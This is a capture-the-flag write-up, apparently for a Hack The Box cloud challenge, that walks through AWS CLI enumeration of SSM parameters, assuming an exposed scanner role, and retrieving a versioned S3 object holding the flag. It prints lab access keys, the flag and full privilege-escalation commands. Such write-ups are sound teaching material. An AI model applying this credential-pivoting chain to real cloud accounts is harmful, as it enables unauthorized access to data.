# False Ferry Writeup

## Category

Cloud / AWS IAM / SSM / S3

## Challenge

**Stormbound Coalition - False Ferry**

Lysa Harrowmere must find the earlier crossing list, prove who changed the ferry dock, and get the soldiers onto the correct boat before Vaultrune cuts the road.

The challenge provided AWS-style credentials for the IAM user `coalition-ferry-clerk` and instructed that crossing batch metadata lives in Systems Manager under:

```text
/ferry/crossing/
```

The prompt also warned that the namespace must be cataloged before reading any parameter value.

## Given Information

```text
AWS API endpoint: http://154.57.164.67:31050
Region: us-east-1
IAM user: coalition-ferry-clerk
Access key ID: AKIA569BM6MLWBJKD5IX
Secret access key: opjnsk6lO4T8EZ8DSSfL6WY5n+/PfzhOTp2/4HPQ
Flag format: HTB{...}
```

A second service was available on port `30672`, but it was only the briefing/web UI port. AWS CLI requests against it failed because the service did not support AWS-style POST requests.

## Summary

The solution was to use the AWS-compatible endpoint on port `31050`, enumerate SSM Parameter Store names under `/ferry/crossing/`, read the live crossing metadata, assume the scanner role exposed in that metadata, and then retrieve the referenced version of an S3 manifest object.

The flag was stored in the referenced S3 object version.

## Steps

### 1. Configure AWS CLI

```bash
export AWS_ENDPOINT_URL='http://154.57.164.67:31050'
export AWS_DEFAULT_REGION='us-east-1'
export AWS_ACCESS_KEY_ID='AKIA569BM6MLWBJKD5IX'
export AWS_SECRET_ACCESS_KEY='opjnsk6lO4T8EZ8DSSfL6WY5n+/PfzhOTp2/4HPQ'
unset AWS_SESSION_TOKEN
```

### 2. Confirm the identity

```bash
aws sts get-caller-identity --endpoint-url "$AWS_ENDPOINT_URL"
```

Output:

```json
{
    "UserId": "AIDA4ELP3GLX3ZTMHU8Q",
    "Account": "584729103648",
    "Arn": "arn:aws:iam::584729103648:user/coalition-ferry-clerk"
}
```

### 3. Catalog the SSM namespace

The prompt required cataloging the namespace before reading any parameter value.

```bash
aws ssm describe-parameters \
  --endpoint-url "$AWS_ENDPOINT_URL" \
  --parameter-filters "Key=Name,Option=BeginsWith,Values=/ferry/crossing/" \
  --query 'Parameters[].Name' \
  --output text
```

Discovered parameters:

```text
/ferry/crossing/live-crossing-id
/ferry/crossing/CROSSING-VOID-9B11
/ferry/crossing/CROSSING-CLOSED-5E22
/ferry/crossing/CROSSING-DRAFT-8D40
/ferry/crossing/CROSSING-VOID-3C21
/ferry/crossing/CROSSING-7A3F
/ferry/crossing/CROSSING-VOID-1A04
/ferry/crossing/CROSSING-VOID-2D77
```

A bulk recursive read failed:

```bash
aws ssm get-parameters-by-path \
  --endpoint-url "$AWS_ENDPOINT_URL" \
  --path '/ferry/crossing/' \
  --recursive \
  --with-decryption \
  --output json
```

Error:

```text
AccessDeniedException: User is not authorized to perform: ssm:GetParametersByPath
```

This indicated that recursive path reads were blocked, but exact parameter reads could still work.

### 4. Read the live crossing ID

```bash
aws ssm get-parameter \
  --endpoint-url "$AWS_ENDPOINT_URL" \
  --name '/ferry/crossing/live-crossing-id' \
  --with-decryption \
  --query 'Parameter.Value' \
  --output text
```

Output:

```text
CROSSING-7A3F
```

### 5. Read the live crossing metadata

```bash
aws ssm get-parameter \
  --endpoint-url "$AWS_ENDPOINT_URL" \
  --name '/ferry/crossing/CROSSING-7A3F' \
  --with-decryption \
  --query 'Parameter.Value' \
  --output text
```

Output:

```json
{
  "crossing_id": "CROSSING-7A3F",
  "status": "AUTHORIZED",
  "issuer": "stormbound-coalition-ferry-office",
  "scanner_role_arn": "arn:aws:iam::584729103648:role/ferry-crossing-scanner",
  "scanner_external_id": "ferry-crossing-scanner-7a3f",
  "manifest_bucket": "ferry-crossing-manifest",
  "manifest_object_key": "manifests/morning-crossing-order.txt",
  "manifest_version_id": "1d2f4e48-1225-4e99-9f28-02bc57911b26",
  "record_type": "crossing_manifest"
}
```

Important values:

```text
Role ARN: arn:aws:iam::584729103648:role/ferry-crossing-scanner
External ID: ferry-crossing-scanner-7a3f
Bucket: ferry-crossing-manifest
Object key: manifests/morning-crossing-order.txt
Version ID: 1d2f4e48-1225-4e99-9f28-02bc57911b26
```

### 6. Attempt direct S3 object access

```bash
aws s3api get-object \
  --endpoint-url "$AWS_ENDPOINT_URL" \
  --bucket ferry-crossing-manifest \
  --key manifests/morning-crossing-order.txt \
  --version-id 1d2f4e48-1225-4e99-9f28-02bc57911b26 \
  morning-crossing-order.txt
```

This failed with:

```text
AccessDenied: User is not authorized to perform: s3:GetObjectVersion
```

The clerk user could read SSM metadata but could not directly retrieve the S3 object version.

### 7. Assume the scanner role

The SSM metadata exposed both a role ARN and an external ID. These were used with STS `AssumeRole`.

```bash
aws sts assume-role \
  --endpoint-url "$AWS_ENDPOINT_URL" \
  --role-arn arn:aws:iam::584729103648:role/ferry-crossing-scanner \
  --role-session-name ferry-scan \
  --external-id ferry-crossing-scanner-7a3f \
  > scanner-creds.json
```

Export the temporary credentials:

```bash
export AWS_ACCESS_KEY_ID=$(jq -r '.Credentials.AccessKeyId' scanner-creds.json)
export AWS_SECRET_ACCESS_KEY=$(jq -r '.Credentials.SecretAccessKey' scanner-creds.json)
export AWS_SESSION_TOKEN=$(jq -r '.Credentials.SessionToken' scanner-creds.json)
```

### 8. List S3 object versions

```bash
aws s3api list-object-versions \
  --endpoint-url "$AWS_ENDPOINT_URL" \
  --bucket ferry-crossing-manifest \
  --prefix manifests/morning-crossing-order.txt \
  --output json
```

Relevant versions:

```text
55481cbe-e2cd-484b-94ef-a808544cbcaf  latest
9607654d-fb61-48fa-89e2-e349cfcbec5e  older
1d2f4e48-1225-4e99-9f28-02bc57911b26  referenced by SSM
```

### 9. Download the referenced manifest version

```bash
aws s3api get-object \
  --endpoint-url "$AWS_ENDPOINT_URL" \
  --bucket ferry-crossing-manifest \
  --key manifests/morning-crossing-order.txt \
  --version-id 1d2f4e48-1225-4e99-9f28-02bc57911b26 \
  live-morning-crossing-order.txt
```

Then read the file:

```bash
cat live-morning-crossing-order.txt
```

Output:

```text
CROSSING RELEASE RECORD
Batch: CROSSING-7A3F
Authorized by: Stormbound Coalition Ferry Office
HTB{ferry_crossing_dock_seal_828ec8fe7b0237437fe185e23802dead}
```

## Technique

This challenge combined several common AWS cloud exploitation ideas:

1. Distinguishing the web briefing port from the AWS API endpoint.
2. Enumerating SSM parameters with `ssm:DescribeParameters`.
3. Bypassing blocked recursive reads by using exact-name `ssm:GetParameter`.
4. Extracting role assumption details from SSM metadata.
5. Using `sts:AssumeRole` with an external ID.
6. Reading a specific S3 object version with the assumed role.

## Final Flag

```text
HTB{ferry_crossing_dock_seal_828ec8fe7b0237437fe185e23802dead}
```
